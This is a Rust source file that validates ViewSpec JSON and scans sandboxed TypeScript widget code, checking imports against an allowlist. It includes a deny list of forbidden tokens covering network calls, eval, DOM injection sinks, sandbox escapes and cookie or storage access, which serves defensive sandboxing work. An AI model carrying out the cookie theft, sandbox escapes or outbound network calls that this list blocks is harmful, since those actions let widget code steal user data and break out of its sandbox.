    let has_endpoint = rpc.endpoint.as_deref().is_some_and(|s| !s.trim().is_empty());
    let has_plugin = rpc.plugin.as_deref().is_some_and(|s| !s.trim().is_empty())
        || rpc.kind.as_deref().is_some_and(|s| !s.trim().is_empty())
        || rpc.action.as_deref().is_some_and(|s| !s.trim().is_empty());

    match (has_endpoint, has_plugin) {
        (true, true) => {
            diags.push(VerifyDiagnostic::new(
                path,
                "ambiguous_rpc_source",
                "rpc source must declare either endpoint OR plugin/kind/action, not both",
                None,
            ));
        }
        (false, false) => {
            diags.push(VerifyDiagnostic::new(
                path,
                "missing_rpc_target",
                "rpc source requires either endpoint ('/api/...') or plugin + kind + action",
                None,
            ));
        }
        (true, false) => {
            let ep = rpc.endpoint.as_deref().unwrap_or("").trim();
            let safe = ep.starts_with("/api/")
                && !ep.contains("..")
                && !ep.contains("//")
                && !ep.contains('?')
                && !ep.contains('#')
                && ep.bytes().all(|b| b > 0x20 && b < 0x7f);
            if !safe {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.endpoint"),
                    "invalid_endpoint",
                    format!("rpc endpoint '{ep}' must be a clean same-origin '/api/...' path"),
                    Some("Pass query parameters via rpc.query instead of '?' in endpoint."),
                ));
            }
        }
        (false, true) => {
            if tainted {
                diags.push(VerifyDiagnostic::new(
                    path,
                    "tainted_plugin_rpc_blocked",
                    "plugin POST RPC sources are not permitted on tainted ViewSpec surfaces",
                    Some("Use a Store read or a read-only same-origin GET '/api/...' endpoint on tainted surfaces."),
                ));
            }
            let plugin = rpc.plugin.as_deref().unwrap_or("").trim();
            let kind = rpc.kind.as_deref().unwrap_or("").trim();
            let action = rpc.action.as_deref().unwrap_or("").trim();
            if !impromptu_core::plugin::is_valid_plugin_ident(plugin) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.plugin"),
                    "invalid_identifier",
                    format!("invalid rpc plugin '{plugin}'"),
                    None,
                ));
            }
            if !impromptu_core::plugin::is_valid_plugin_ident(kind) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.kind"),
                    "invalid_identifier",
                    format!("invalid rpc widget kind '{kind}'"),
                    None,
                ));
            }
            require_non_empty(
                action,
                &format!("{path}.action"),
                "empty_field",
                "rpc action name is required",
                diags,
            );
        }
    }

    if let Some(rp) = rpc.rows_path.as_deref() {
        if !is_safe_rows_path(rp) {
            diags.push(VerifyDiagnostic::new(
                format!("{path}.rows_path"),
                "invalid_rows_path",
                format!("invalid rows_path '{rp}'"),
                Some("Use a simple dotted field path like 'data.rows' or 'items'."),
            ));
        }
    }
    if let Some(ms) = rpc.poll_ms {
        if !(1_000..=3_600_000).contains(&ms) {
            diags.push(VerifyDiagnostic::new(
                format!("{path}.poll_ms"),
                "invalid_poll_ms",
                format!("rpc poll_ms {ms} must be between 1000 and 3600000"),
                None,
            ));
        }
    }
}

fn validate_rpc_action_target(target: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    let Some(rest) = target.trim().strip_prefix("rpc:") else {
        return;
    };
    let parts: Vec<&str> = rest.split(':').collect();
    if parts.len() != 3
        || !impromptu_core::plugin::is_valid_plugin_ident(parts[0])
        || !impromptu_core::plugin::is_valid_plugin_ident(parts[1])
        || parts[2].trim().is_empty()
    {
        diags.push(VerifyDiagnostic::new(
            path,
            "invalid_rpc_target",
            format!("rpc action target '{target}' must follow 'rpc:<plugin>:<kind>:<action>'"),
            None,
        ));
    }
}

fn validate_view_sources_and_actions(
    spec: &ViewSpec,
    tainted: bool,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    for (name, src) in &spec.sources {
        let p = format!("$.sources.{name}");
        if let Err(e) = validate_identifier("source", name) {
            diags.push(VerifyDiagnostic::new(&p, "invalid_identifier", e, None));
        }
        if let Some(sid) = src.store_id.as_deref() {
            if let Err(e) = validate_identifier("store_id", sid) {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.store_id"),
                    "invalid_identifier",
                    e,
                    None,
                ));
            }
        }
        match (&src.read, &src.rpc) {
            (Some(read), None) => validate_store_read(read, &format!("{p}.read"), diags),
            (None, Some(rpc)) => validate_rpc_source(rpc, &format!("{p}.rpc"), tainted, diags),
            (Some(_), Some(_)) => diags.push(VerifyDiagnostic::new(
                &p,
                "ambiguous_source",
                format!("source '{name}' must specify either 'read' or 'rpc', not both"),
                None,
            )),
            (None, None) => diags.push(VerifyDiagnostic::new(
                &p,
                "missing_source_backend",
                format!("source '{name}' requires either 'read' (StoreRead) or 'rpc'"),
                None,
            )),
        }
        for (i, clause) in src.r#where.iter().enumerate() {
            check_path_field(&clause.path, &format!("{p}.where[{i}].path"), diags);
        }
        if let Some(sort) = &src.sort {
            check_path_field(&sort.path, &format!("{p}.sort.path"), diags);
        }
    }

    for (name, act) in &spec.actions {
        let p = format!("$.actions.{name}");
        if let Err(e) = validate_identifier("action", name) {
            diags.push(VerifyDiagnostic::new(&p, "invalid_identifier", e, None));
        }
        require_non_empty(&act.label, &format!("{p}.label"), "empty_field", "action label is required", diags);
        require_non_empty(&act.target, &format!("{p}.target"), "empty_field", "action target is required", diags);
        validate_rpc_action_target(&act.target, &format!("{p}.target"), diags);
        if is_denied_surface_capability(&act.capability) {
            diags.push(VerifyDiagnostic::new(
                format!("{p}.capability"),
                "capability_denied",
                format!("action '{name}' requests forbidden capability '{}'", act.capability),
                None,
            ));
        }
        if act.door == DoorClass::OneWay {
            match &act.confirm {
                None => diags.push(VerifyDiagnostic::new(
                    format!("{p}.confirm"),
                    "missing_confirm",
                    format!("one_way action '{name}' must declare confirm metadata"),
                    Some("Provide confirm: { title, summary, blast_radius, confirm_label }."),
                )),
                Some(c) => {
                    require_non_empty(&c.title, &format!("{p}.confirm.title"), "empty_field", "confirm.title required", diags);
                    require_non_empty(&c.summary, &format!("{p}.confirm.summary"), "empty_field", "confirm.summary required", diags);
                    require_non_empty(&c.blast_radius, &format!("{p}.confirm.blast_radius"), "empty_field", "confirm.blast_radius required", diags);
                    require_non_empty(&c.confirm_label, &format!("{p}.confirm.confirm_label"), "empty_field", "confirm.confirm_label required", diags);
                }
            }
        }
    }
}

fn require_source(spec: &ViewSpec, src: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if !spec.sources.contains_key(src) {
        diags.push(VerifyDiagnostic::new(
            path,
            "unknown_source",
            format!("unknown source '{src}'"),
            Some("Declare the source in $.sources before referencing it."),
        ));
    }
}

fn validate_collection_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::List {
            source,
            row_key,
            primary,
            secondary,
            badge,
            empty_label,
            row_actions,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(primary, &format!("{p}.primary"), diags);
            if let Some(s) = secondary {
                check_path_field(s, &format!("{p}.secondary"), diags);
            }
            if let Some(b) = badge {
                check_path_field(b, &format!("{p}.badge"), diags);
            }
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "list empty_label is required", diags);
            for (ai, aid) in row_actions.iter().enumerate() {
                if !spec.actions.contains_key(aid) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.row_actions[{ai}]"),
                        "unknown_action",
                        format!("unknown action '{aid}'"),
                        None,
                    ));
                }
            }
        }
        ViewAtom::Feed {
            source,
            row_key,
            author,
            avatar_text,
            timestamp,
            body,
            role,
            chips,
            unread,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(author, &format!("{p}.author"), diags);
            check_path_field(body, &format!("{p}.body"), diags);
            if let Some(av) = avatar_text {
                check_path_field(av, &format!("{p}.avatar_text"), diags);
            }
            if let Some(ts) = timestamp {
                check_path_field(ts, &format!("{p}.timestamp"), diags);
            }
            if let Some(rl) = role {
                check_path_field(rl, &format!("{p}.role"), diags);
            }
            if let Some(un) = unread {
                check_path_field(un, &format!("{p}.unread"), diags);
            }
            for (ci, cp) in chips.iter().enumerate() {
                check_path_field(cp, &format!("{p}.chips[{ci}]"), diags);
            }
            require_non_empty(
                empty_label,
                &format!("{p}.empty_label"),
                "missing_empty_label",
                "feed empty_label is required",
                diags,
            );
        }
        ViewAtom::Table {
            source,
            row_key,
            columns,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            if columns.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.columns"),
                    "empty_columns",
                    "table must declare at least 1 column",
                    None,
                ));
            }
            for (ci, col) in columns.iter().enumerate() {
                check_path_field(&col.path, &format!("{p}.columns[{ci}].path"), diags);
            }
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "table empty_label is required", diags);
        }
        ViewAtom::Board {
            source,
            row_key,
            lane_path,
            lanes,
            card_title,
            card_meta,
            move_action,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(lane_path, &format!("{p}.lane_path"), diags);
            check_path_field(card_title, &format!("{p}.card_title"), diags);
            if let Some(m) = card_meta {
                check_path_field(m, &format!("{p}.card_meta"), diags);
            }
            if lanes.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.lanes"),
                    "empty_lanes",
                    "board must declare at least 1 lane",
                    None,
                ));
            }
            if let Some(aid) = move_action {
                match spec.actions.get(aid) {
                    None => diags.push(VerifyDiagnostic::new(
                        format!("{p}.move_action"),
                        "unknown_action",
                        format!("unknown move_action '{aid}'"),
                        None,
                    )),
                    Some(act) if act.door != DoorClass::TwoWay => diags.push(VerifyDiagnostic::new(
                        format!("{p}.move_action"),
                        "door_mismatch",
                        format!("board move_action '{aid}' must be two_way"),
                        None,
                    )),
                    _ => {}
                }
            }
        }
        _ => {}
    }
}

fn validate_detail_and_metric_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::Kv { source, bind, fields, .. } => {
            if let Some(s) = source {
                require_source(spec, s, &format!("{p}.source"), diags);
            } else if let Some(b) = bind {
                check_path_field(b, &format!("{p}.bind"), diags);
            } else {
                diags.push(VerifyDiagnostic::new(
                    p,
                    "missing_binding",
                    "kv atom requires either source or bind",
                    None,
                ));
            }
            for (fi, f) in fields.iter().enumerate() {
                check_path_field(&f.path, &format!("{p}.fields[{fi}].path"), diags);
            }
        }
        ViewAtom::Sparkline {
            source,
            value_path,
            label,
            unit,
            explain,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(value_path, &format!("{p}.value_path"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "sparkline label is required", diags);
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "sparkline unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "sparkline explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "sparkline empty_label is required", diags);
        }
        ViewAtom::Chart {
            source,
            label,
            unit,
            explain,
            x_path,
            y_path,
            series_path,
            series,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(x_path, &format!("{p}.x_path"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "chart label is required", diags);
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "chart unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "chart explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "chart empty_label is required", diags);
            if let Some(sp) = series_path {
                check_path_field(sp, &format!("{p}.series_path"), diags);
            }
            if let Some(yp) = y_path {
                check_path_field(yp, &format!("{p}.y_path"), diags);
            } else if series.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    p,
                    "missing_chart_series",
                    "chart atom requires either y_path or at least one entry in series",
                    None,
                ));
            }
            for (si, s) in series.iter().enumerate() {
                require_non_empty(&s.key, &format!("{p}.series[{si}].key"), "empty_field", "series key is required", diags);
                require_non_empty(&s.label, &format!("{p}.series[{si}].label"), "empty_field", "series label is required", diags);
                check_path_field(&s.value_path, &format!("{p}.series[{si}].value_path"), diags);
            }
        }
        ViewAtom::MetricChip {
            label,
            source,
            agg,
            value_path,
            unit,
            explain,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            require_non_empty(label, &format!("{p}.label"), "empty_field", "metric_chip label is required", diags);
            if *agg != MetricAgg::Count {
                match value_path {
                    Some(vp) => check_path_field(vp, &format!("{p}.value_path"), diags),
                    None => diags.push(VerifyDiagnostic::new(
                        format!("{p}.value_path"),
                        "missing_value_path",
                        "non-count metric_chip requires value_path",
                        None,
                    )),
                }
            } else if let Some(vp) = value_path {
                check_path_field(vp, &format!("{p}.value_path"), diags);
            }
            require_non_empty(unit, &format!("{p}.unit"), "missing_unit", "metric_chip unit is required", diags);
            require_non_empty(explain, &format!("{p}.explain"), "missing_explain", "metric_chip explain is required (explain-the-number)", diags);
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "metric_chip empty_label is required", diags);
        }
        _ => {}
    }
}

fn validate_control_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::FilterBar {
            source,
            search_param,
            filters,
            sort_param,
            ..
        } => {
            if let Some(s) = source {
                require_source(spec, s, &format!("{p}.source"), diags);
            }
            if let Some(sp) = search_param {
                if !spec.params.contains_key(sp) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.search_param"),
                        "unknown_param",
                        format!("unknown search_param '{sp}'"),
                        None,
                    ));
                }
            }
            if let Some(sp) = sort_param {
                if !spec.params.contains_key(sp) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.sort_param"),
                        "unknown_param",
                        format!("unknown sort_param '{sp}'"),
                        None,
                    ));
                }
            }
            for (fi, item) in filters.iter().enumerate() {
                if !spec.params.contains_key(&item.param) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.filters[{fi}].param"),
                        "unknown_param",
                        format!("unknown filter param '{}'", item.param),
                        None,
                    ));
                }
                if let Some(field) = &item.from_source_field {
                    check_path_field(field, &format!("{p}.filters[{fi}].from_source_field"), diags);
                }
            }
        }
        ViewAtom::Text { template, .. } => {
            require_non_empty(template, &format!("{p}.template"), "empty_field", "text template is required", diags);
        }
        ViewAtom::Button { label, action_id, .. } => {
            require_non_empty(label, &format!("{p}.label"), "empty_field", "button label is required", diags);
            if !spec.actions.contains_key(action_id) {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "unknown_action",
                    format!("unknown action_id '{action_id}'"),
                    None,
                ));
            }
        }
        ViewAtom::ConfirmGate {
            action_id,
            trigger_label,
            title,
            summary,
            blast_radius,
            confirm_label,
            ..
        } => {
            require_non_empty(trigger_label, &format!("{p}.trigger_label"), "empty_field", "trigger_label is required", diags);
            require_non_empty(title, &format!("{p}.title"), "empty_field", "confirm_gate title is required", diags);
            require_non_empty(summary, &format!("{p}.summary"), "empty_field", "confirm_gate summary is required", diags);
            require_non_empty(blast_radius, &format!("{p}.blast_radius"), "empty_field", "confirm_gate blast_radius is required", diags);
            require_non_empty(confirm_label, &format!("{p}.confirm_label"), "empty_field", "confirm_gate confirm_label is required", diags);
            match spec.actions.get(action_id) {
                None => diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "unknown_action",
                    format!("unknown confirm_gate action_id '{action_id}'"),
                    None,
                )),
                Some(act) if act.door != DoorClass::OneWay => diags.push(VerifyDiagnostic::new(
                    format!("{p}.action_id"),
                    "door_mismatch",
                    format!("confirm_gate action '{action_id}' must be tagged door: 'one_way'"),
                    None,
                )),
                _ => {}
            }
        }
        _ => {}
    }
}

pub fn verify_view_spec_json(
    raw_json: &str,
    tainted_override: bool,
) -> Result<VerifiedViewSpec, Vec<VerifyDiagnostic>> {
    if raw_json.len() > MAX_VIEW_SPEC_BYTES {
        return Err(vec![VerifyDiagnostic::new(
            "$",
            "size_exceeded",
            format!("ViewSpec JSON exceeds {} KiB limit ({} bytes)", MAX_VIEW_SPEC_BYTES / 1024, raw_json.len()),
            Some("Reduce atoms/fields or split into separate views."),
        )]);
    }
    let raw_val: Value = serde_json::from_str(raw_json).map_err(|e| {
        vec![VerifyDiagnostic::new(
            "$",
            "invalid_json",
            format!("malformed ViewSpec JSON: {e}"),
            None,
        )]
    })?;
    let mut diags = Vec::new();
    scan_json_value(&raw_val, "$", 0, &mut diags);

    let spec: ViewSpec = match serde_json::from_value(raw_val) {
        Ok(s) => s,
        Err(e) => {
            diags.push(VerifyDiagnostic::new(
                "$",
                "schema_error",
                format!("ViewSpec schema violation: {e}"),
                Some("Allowed atom kinds: list, feed, table, board, kv, sparkline, chart, filter_bar, metric_chip, text, button, confirm_gate."),
            ));
            return Err(diags);
        }
    };

    if spec.v != 1 {
        diags.push(VerifyDiagnostic::new(
            "$.v",
            "unsupported_version",
            format!("unsupported ViewSpec version {}; expected 1", spec.v),
            None,
        ));
    }
    require_non_empty(&spec.title, "$.title", "empty_field", "ViewSpec title is required", &mut diags);
    if spec.atoms.is_empty() {
        diags.push(VerifyDiagnostic::new("$.atoms", "empty_atoms", "ViewSpec must contain at least 1 atom", None));
    } else if spec.atoms.len() > MAX_VIEW_ATOMS {
        diags.push(VerifyDiagnostic::new(
            "$.atoms",
            "too_many_atoms",
            format!("ViewSpec has {} atoms; maximum is {MAX_VIEW_ATOMS}", spec.atoms.len()),
            None,
        ));
    }

    let surface_tainted = tainted_override || spec.tainted || spec.surface_tainted;
    validate_capabilities(&spec.capabilities, "$.capabilities", &mut diags);
    validate_view_sources_and_actions(&spec, surface_tainted, &mut diags);

    for (i, atom) in spec.atoms.iter().enumerate() {
        let p = format!("$.atoms[{i}]");
        validate_collection_atom(&spec, &p, atom, &mut diags);
        validate_detail_and_metric_atom(&spec, &p, atom, &mut diags);
        validate_control_atom(&spec, &p, atom, &mut diags);
    }

    if !diags.is_empty() {
        return Err(diags);
    }

    let effective_capabilities = clamp_capabilities(&spec.capabilities, surface_tainted);
    Ok(VerifiedViewSpec {
        spec,
        effective_capabilities,
        tainted: surface_tainted,
        surface_tainted,
    })
}

/// Strip `//` and `/* ... */` JS/TS comments while preserving string literals
/// and line breaks so line numbers stay aligned and `/* x */ fetch(...)` cannot hide code.
fn strip_js_comments(src: &str) -> String {
    let bytes = src.as_bytes();
    let mut out = String::with_capacity(src.len());
    let mut i = 0;
    let mut quote: Option<u8> = None;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            out.push(b as char);
            if b == b'\\' && i + 1 < bytes.len() {
                i += 1;
                out.push(bytes[i] as char);
            } else if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'\'' || b == b'"' || b == b'`' {
            quote = Some(b);
            out.push(b as char);
            i += 1;
            continue;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        if b == b'/' && i + 1 < bytes.len() && bytes[i + 1] == b'*' {
            i += 2;
            out.push(' ');
            while i + 1 < bytes.len() && !(bytes[i] == b'*' && bytes[i + 1] == b'/') {
                if bytes[i] == b'\n' {
                    out.push('\n');
                }
                i += 1;
            }
            i = (i + 2).min(bytes.len());
            continue;
        }
        // Preserve multi-byte UTF-8 characters safely.
        if let Some(ch) = src[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            i += 1;
        }
    }
    out
}

fn line_number_at(src: &str, byte_offset: usize) -> usize {
    src[..byte_offset.min(src.len())]
        .bytes()
        .filter(|&b| b == b'\n')
        .count()
        + 1
}

fn parse_quoted_specifier(tail: &str) -> Option<String> {
    let trimmed = tail.trim_start();
    for q in ['\'', '"'] {
        if let Some(rest) = trimmed.strip_prefix(q) {
            if let Some(end) = rest.find(q) {
                return Some(rest[..end].to_string());
            }
        }
    }
    None
}

/// Extract all static module specifiers across single- and multi-line `import` / `export ... from`
/// statements from comment-stripped TypeScript source.
fn extract_import_specifiers(clean_src: &str) -> Vec<(usize, String)> {
    let mut out = Vec::new();
    let bytes = clean_src.as_bytes();
    let mut i = 0;
    let is_ident = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'$';

    while i < bytes.len() {
        let prev_ident = i > 0 && is_ident(bytes[i - 1]);
        if !prev_ident {
            // 1. Bare side-effect `import '...'` or `import "..."`
            if clean_src[i..].starts_with("import")
                && i + 6 < bytes.len()
                && !is_ident(bytes[i + 6])
            {
                let after_kw = &clean_src[i + 6..];
                if let Some(spec) = parse_quoted_specifier(after_kw) {
                    out.push((line_number_at(clean_src, i), spec));
                    i += 6;
                    continue;
                }
            }
            // 2. Any `from '...'` / `from "..."` clause (covers single- and multi-line import & export-from)
            if clean_src[i..].starts_with("from")
                && i + 4 < bytes.len()
                && !is_ident(bytes[i + 4])
            {
                let after_kw = &clean_src[i + 4..];
                if after_kw.starts_with(|c: char| c.is_ascii_whitespace() || c == '\'' || c == '"') {
                    if let Some(spec) = parse_quoted_specifier(after_kw) {
                        out.push((line_number_at(clean_src, i), spec));
                        i += 4;
                        continue;
                    }
                }
            }
        }
        i += 1;
    }
    out
}

fn has_mount_export(clean_src: &str) -> bool {
    clean_src.lines().any(|line| {
        let t = line.trim();
        t.starts_with("export const mount")
            || t.starts_with("export function mount")
            || t.starts_with("export async function mount")
            || t.starts_with("export let mount")
            || (t.starts_with("export {") && t.contains("mount"))
    })
}

fn scan_widget_source(src: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if src.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "empty_source",
            "widget module_ts must not be empty",
            None,
        ));
        return;
    }
    if src.len() > MAX_WIDGET_SOURCE_BYTES {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "size_exceeded",
            format!(
                "widget module_ts exceeds {} KiB limit ({} bytes)",
                MAX_WIDGET_SOURCE_BYTES / 1024,
                src.len()
            ),
            Some("Keep generated widgets concise and compose from @imp/* primitives."),
        ));
        return;
    }

    let palette_lines: std::collections::HashSet<usize> = src
        .lines()
        .enumerate()
        .filter(|(_, line)| line.contains("palette-literal"))
        .map(|(idx, _)| idx + 1)
        .collect();
    let clean_src = strip_js_comments(src);

    if !has_mount_export(&clean_src) {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "missing_mount_export",
            "widget module must export `mount` (`export const mount: WidgetMount = ...` or `export function mount(...)`)",
            None,
        ));
    }

    for (line_no, spec) in extract_import_specifiers(&clean_src) {
        if !is_allowed_sdk_import(spec.as_str()) {
            diags.push(VerifyDiagnostic::new(
                format!("$.module_ts:{line_no}"),
                "forbidden_import",
                format!("import '{spec}' is not allowed in sandboxed widgets"),
                Some("Only @imp/{sdk,theme,theme/*,components/*.js,core/*} imports are permitted."),
            ));
        }
    }

    const FORBIDDEN_TOKENS: &[(&str, &str, &str)] = &[
        ("import(", "forbidden_dynamic_import", "dynamic import() is forbidden in sandboxed widgets"),
        ("fetch(", "forbidden_network", "fetch() is forbidden; use IMP_WIDGET"),
        ("WebSocket", "forbidden_network", "WebSocket is forbidden; use IMP_WIDGET"),
        ("XMLHttpRequest", "forbidden_network", "XMLHttpRequest is forbidden; use IMP_WIDGET"),
        ("EventSource", "forbidden_network", "EventSource is forbidden; use IMP_WIDGET.onUpdate()"),
        ("eval(", "forbidden_eval", "eval() is forbidden"),
        ("new Function", "forbidden_eval", "new Function() is forbidden"),
        ("Function(", "forbidden_eval", "Function() constructor is forbidden"),
        ("innerHTML", "forbidden_dom_sink", "innerHTML is forbidden; construct DOM via @imp/components/*.js or textContent"),
        ("outerHTML", "forbidden_dom_sink", "outerHTML is forbidden"),
        ("document.write", "forbidden_dom_sink", "document.write is forbidden"),
        ("window.parent", "forbidden_escape", "direct window.parent access is forbidden; use IMP_WIDGET"),
        ("window.top", "forbidden_escape", "direct window.top access is forbidden"),
        ("parent.document", "forbidden_escape", "parent.document access is forbidden"),
        ("top.document", "forbidden_escape", "top.document access is forbidden"),
        ("document.cookie", "forbidden_escape", "document.cookie access is forbidden"),
        ("localStorage", "forbidden_storage", "localStorage is forbidden; use IMP_WIDGET.getState()/setState()"),
        ("sessionStorage", "forbidden_storage", "sessionStorage is forbidden; use IMP_WIDGET.getState()/setState()"),
        ("createObjectURL", "forbidden_blob_url", "URL.createObjectURL is forbidden in sandboxed widgets"),
        ("new Worker", "forbidden_worker", "Web Workers are forbidden in sandboxed widgets"),
        ("SharedWorker", "forbidden_worker", "SharedWorker is forbidden in sandboxed widgets"),
        ("http://", "forbidden_url", "external http:// URLs are forbidden"),
        ("https://", "forbidden_url", "external https:// URLs are forbidden"),
        ("!important", "forbidden_css", "!important overrides are forbidden"),
    ];

    for (idx, line) in clean_src.lines().enumerate() {
        let line_no = idx + 1;
        for &(tok, code, msg) in FORBIDDEN_TOKENS {
            if line.contains(tok) {
                diags.push(VerifyDiagnostic::new(
                    format!("$.module_ts:{line_no}"),
                    code,
                    msg,
                    None,
                ));
            }
        }
        if !palette_lines.contains(&line_no) && contains_raw_hex_color(line) {
            diags.push(VerifyDiagnostic::new(
                format!("$.module_ts:{line_no}"),
                "raw_hex_color",
                "raw hex color literals are forbidden; use --imp-* CSS tokens",
                Some("Use var(--imp-...) tokens or tag intentional swatches with /* palette-literal */."),
            ));
        }
    }
}

pub fn resolve_swarm_tmp_root(override_root: Option<&Path>) -> PathBuf {
    if let Some(p) = override_root {
        let _ = std::fs::create_dir_all(p);
        return p.to_path_buf();
    }
    if let Ok(raw) = std::env::var("SWARM_TMP_ROOT") {
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            let p = PathBuf::from(trimmed);
            if std::fs::create_dir_all(&p).is_ok() {
                return p;
            }
        }
    }
    std::env::temp_dir()
}

fn resolve_tsc_command(opts: &WidgetVerifyOptions) -> Option<(PathBuf, Option<PathBuf>)> {
    if let Some(tsc) = opts.tsc_bin.clone() {
        return Some((tsc, opts.node_bin.clone()));
    }
    let node_bin = opts.node_bin.clone().or_else(|| {
        std::env::var("NODE_BIN")
            .ok()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .map(PathBuf::from)
    });
    if let Ok(raw) = std::env::var("TSC_BIN") {
        let trimmed = raw.trim();
        if !trimmed.is_empty() {
            return Some((PathBuf::from(trimmed), node_bin));
        }
    }
    if let Ok(path_env) = std::env::var("PATH") {
        for dir in std::env::split_paths(&path_env) {
            let cand = dir.join("tsc");
            if cand.is_file() {
                return Some((cand, None));
            }
        }
    }
    None
}

fn read_bounded<R: Read>(mut reader: R, cap: usize) -> String {
    let mut buf = Vec::new();
    let mut limited = reader.by_ref().take(cap as u64);
    let _ = limited.read_to_end(&mut buf);
    String::from_utf8_lossy(&buf).into_owned()
}

fn parse_tsc_diagnostics(output: &str) -> Vec<VerifyDiagnostic> {
    let mut diags = Vec::new();
    for line in output.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        if let Some(rest) = t.strip_prefix("widget.ts(") {
            if let Some((loc, msg)) = rest.split_once("): ") {
                let code = msg
                    .strip_prefix("error ")
                    .and_then(|m| m.split(':').next())
                    .unwrap_or("tsc_error");
                diags.push(VerifyDiagnostic::new(
                    format!("$.module_ts:{loc}"),
                    code,
                    msg.to_string(),
                    None,
                ));
                continue;
            }
        }
        if t.contains("error TS") {
            diags.push(VerifyDiagnostic::new(
                "$.module_ts",
                "tsc_error",
                t.to_string(),
                None,
            ));
        }
    }
    if diags.is_empty() && !output.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(
            "$.module_ts",
            "tsc_error",
            output.trim().to_string(),
            None,
        ));
    }
    diags
}

fn wait_for_tsc_group(
    mut group: ChildProcessGroup,
    timeout: Duration,
) -> (Option<std::process::ExitStatus>, String, String) {
    let (_stdin, stdout_pipe, stderr_pipe) = group.take_std_pipes();
    let stdout_handle = stdout_pipe.map(|r| {
        std::thread::spawn(move || read_bounded(r, MAX_TSC_OUTPUT_BYTES))
    });
    let stderr_handle = stderr_pipe.map(|r| {
        std::thread::spawn(move || read_bounded(r, MAX_TSC_OUTPUT_BYTES))
    });

    let deadline = Instant::now() + timeout;
    let status = loop {
        match group.try_wait() {
            Ok(Some(st)) => {
                group.disarm();
                break Some(st);
            }
            Ok(None) => {
                if Instant::now() >= deadline {
                    group.kill_group();
                    let _ = group.wait();
                    break None;
                }
                std::thread::sleep(Duration::from_millis(15));
            }
            Err(_) => {
                group.kill_group();
                let _ = group.wait();
                break None;
            }
        }
    };

    let stdout = stdout_handle.and_then(|h| h.join().ok()).unwrap_or_default();
    let stderr = stderr_handle.and_then(|h| h.join().ok()).unwrap_or_default();
    (status, stdout, stderr)
}

fn run_bounded_tsc(
    module_ts: &str,
    opts: &WidgetVerifyOptions,
) -> Result<(String, bool), Vec<VerifyDiagnostic>> {
    let Some((tsc_bin, node_bin)) = resolve_tsc_command(opts) else {
        if opts.require_tsc {
            return Err(vec![VerifyDiagnostic::new(
                "$.module_ts",
                "tsc_unavailable",
                "TypeScript compiler (TSC_BIN or tsc in PATH) is unavailable",
                Some("Set TSC_BIN (and NODE_BIN if needed) to a local/vendored tsc binary."),
            )]);
        }
        return Ok((module_ts.to_string(), false));
    };

    let tmp_root = resolve_swarm_tmp_root(opts.tmp_root.as_deref());
    // RAII tempdir guarantees cleanup on success, error, timeout, or panic.
